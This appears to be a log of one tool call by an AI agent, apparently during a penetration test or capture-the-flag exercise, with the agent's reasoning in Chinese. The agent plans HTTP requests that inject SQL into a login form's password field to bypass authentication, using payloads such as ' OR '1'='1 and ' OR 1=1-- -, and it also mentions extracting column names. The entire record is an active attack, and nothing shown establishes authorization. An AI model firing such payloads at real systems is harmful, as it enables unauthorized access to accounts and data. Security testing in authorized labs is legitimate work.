# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 测试password字段是否存在SQL注入，新方向绕过

## Params

```json
{"@action":"tool_compose","human_readable_thought":"测试password字段是否存在SQL注入，新方向绕过","identifier":"test_password_field_sqli","next_movements":[{"id":"extract_col_names_concat","op":"doing"},{"content":"测试password字段是否也参与SQL查询，若存在注入则直接OR 1=1绕过","id":"test_password_field_inject","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"test_pw_or\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试password字段SQL注入: username=admin\u0026password=' OR '1'='1 若SQL为WHERE username=... AND password=... 则OR短路绕过\",\"depends_on\":[]},{\"call_id\":\"test_pw_or2\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试password字段SQL注入变体: password=x' OR 1=1# 若MD5被注释则绕过\",\"depends_on\":[]},{\"call_id\":\"test_pw_stacked\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试password字段: password=' OR 1=1-- - 用--注释\",\"depends_on\":[]}]"}
```

